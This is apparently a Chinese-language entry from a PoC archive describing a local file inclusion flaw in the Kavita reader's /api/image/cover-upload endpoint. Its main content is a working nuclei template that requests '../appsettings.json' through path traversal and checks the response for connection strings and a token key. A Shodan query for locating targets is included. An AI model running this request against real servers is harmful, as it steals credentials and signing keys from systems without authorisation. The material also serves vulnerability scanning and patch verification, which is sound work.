---
title: 'kavita-lfi: Kavita - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: kavitareader
product: Kavita
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kavita-lfi.yaml
biupoc_url: https://poc.biu.life/ti/_NmUYwLJO7hqifufdPkEmfB49LDE2qQDNtdQFVXm366Cbpi1F2Whsa2dKZAwAeGf4vGpzw9adWzsStUJ3g
references:
- https://s4e.io/tools/kavita-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/kavita-lfi.yaml
- https://github.com/Kareadita/Kavita
---

# kavita-lfi: Kavita - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_NmUYwLJO7hqifufdPkEmfB49LDE2qQDNtdQFVXm366Cbpi1F2Whsa2dKZAwAeGf4vGpzw9adWzsStUJ3g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Kavita
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kavita - Path Traversal is vulnerable to local file inclusion via abusing the Path Traversal filename parameter of the /api/image/cover-upload.

## PoC

```yaml
id: kavita-lfi

info:
  name: Kavita - Local File Inclusion
  author: arafatansari
  severity: high
  description: |
    Kavita - Path Traversal is vulnerable to local file inclusion via abusing the Path Traversal filename parameter of the /api/image/cover-upload.
  reference:
    - https://huntr.dev/bounties/2eef332b-65d2-4f13-8c39-44a8771a6f18/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
    cpe: cpe:2.3:a:kavitareader:kavita:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"kavita"
    product: kavita
    vendor: kavitareader
  tags: kavita,lfi,huntr,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/api/image/cover-upload?filename=../appsettings.json'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"ConnectionStrings":'
          - '"Path":'
          - '"TokenKey":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022032b790855356832ebc4235d2ffa1ba8c43d051f951037f619ae312bf5618a770022100f9eb0fb4d36cc1bf620747695262fbbd25682df3af2f1c75a6897b19a63c86fa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kavita-lfi-kavita-local-file-inclusion.yaml`](../../pocs/2025/2025_kavita-lfi-kavita-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kavita-lfi.yaml
- https://s4e.io/tools/kavita-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/kavita-lfi.yaml
- https://github.com/Kareadita/Kavita
